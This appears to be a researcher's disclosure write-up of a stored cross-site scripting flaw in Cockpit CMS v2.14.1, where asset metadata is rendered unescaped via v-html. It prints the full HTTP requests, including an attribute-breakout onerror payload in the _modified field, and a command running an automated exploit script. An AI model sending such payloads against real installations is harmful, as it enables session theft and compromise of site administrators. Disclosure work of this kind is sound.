# Stored XSS in Content module via unescaped asset field metadata (_modified) in field-asset.js table/preview renderer (CWE-79/CWE-83)

## Summary

Stored XSS in Content module via unescaped asset field metadata (_modified) in field-asset.js table/preview renderer (CWE-79/CWE-83)

Affected version: [v2.14.1](https://github.com/Cockpit-HQ/Cockpit)

## Disclosure & Acknowledgment

An email reporting this vulnerability was sent to the Cockpit developers on November 11, 2026, following the project's [Security Policy](https://github.com/Cockpit-HQ/Cockpit/security).

The issue was subsequently remediated by the developer. However, I was not credited or acknowledged as the vulnerability finder.

Proof:

![Evidence](evidence/image8.png)

## Walkthrough

### Root Cause:
![Image 1](evidence/image1.png)

builds <img> HTML with src and title interpolated straight from the asset object, then it’s placed via v-html.


In render(), title and mime are escaped (lines 34-35), but value._id and value._modified are interpolated raw into the thumbnail URL, which is then dropped into the src="..." attribute of an <img> string that gets rendered via v-html (lines 42/44 and 64/66). A payload in value._modified like "><img src=q onerror=...> will break out of src=" and injects a new tag.


### Exploitation

```
POST /content/models/save HTTP/1.1
Host: localhost:8080
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
X-Requested-With: XMLHttpRequest
Content-Type: application/json; charset=UTF-8
X-CSRF-TOKEN: eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJjc3JmIjoiYXBwLmNzcmYuMmE3Mzk1ZmUzZTdjYjhiYTFhMjExNWJkYzE3MTYxOTVjNzZlMDhkOTJkNzQzN2JkZTUyNzEzYTQzMTRmZGVmZiJ9.GSDEWkGY5_5_hT-M0f5qVGvotnwv7lzC3h78QFq5kmc
Content-Length: 217
Origin: http://localhost:8080
Connection: keep-alive
Referer: http://localhost:8080/content/models/create
Cookie: PHS7SESS=9636c08dcad0efa7686eef9f328abb95; pH794e61_member_remember=994853a1d075bb9085b7ffc9e95e8b004a7fd3cd; pH794e61_member_id=2; 40d1b2d83998fabacb726e5bc3d22129=b76624209777cf16e318b84ac9355872
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0


{"model":{"name":"xsstest3","label":"xsstest","type":"collection","fields":[{"name":"cover","type":"asset","label":"Cover"}],"preview":[],"group":"teztez","meta":null,"color":null,"revisions":false},"isUpdate":true}
```

![Image 2](evidence/image2.png)


```
POST /content/models/saveItem/xsstest3 HTTP/1.1
Host: localhost:8080
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
X-Requested-With: XMLHttpRequest
Content-Type: application/json; charset=UTF-8
X-CSRF-TOKEN: eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJjc3JmIjoiYXBwLmNzcmYuMmE3Mzk1ZmUzZTdjYjhiYTFhMjExNWJkYzE3MTYxOTVjNzZlMDhkOTJkNzQzN2JkZTUyNzEzYTQzMTRmZGVmZiJ9.GSDEWkGY5_5_hT-M0f5qVGvotnwv7lzC3h78QFq5kmc
Content-Length: 124
Origin: http://localhost:8080
Connection: keep-alive
Referer: http://localhost:8080/content/collection/item/xsstest2
Cookie: PHS7SESS=9636c08dcad0efa7686eef9f328abb95; pH794e61_member_remember=994853a1d075bb9085b7ffc9e95e8b004a7fd3cd; pH794e61_member_id=2; 40d1b2d83998fabacb726e5bc3d22129=b76624209777cf16e318b84ac9355872
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0

{"item":{"cover":{"type":"image","_id":"x","mime":"image/png","_modified":"\"><img src=q onerror=alert(document.domain)>"}}}
```

![Image 3](evidence/image3.png)


![Image 4](evidence/image4.png)

```
http://localhost:8080/content/collection/items/xsstest3
```

![Image 5](evidence/image5.png)



### Automation


```
┌──(kali㉿kali)-[~/Desktop/CVE-Hunt/Cockpit]
└─$ python3 exploit2_xss.py localhost 8080 admin Passw0rd!
```

![Image 6](evidence/image6.png)

![Image 7](evidence/image7.png)
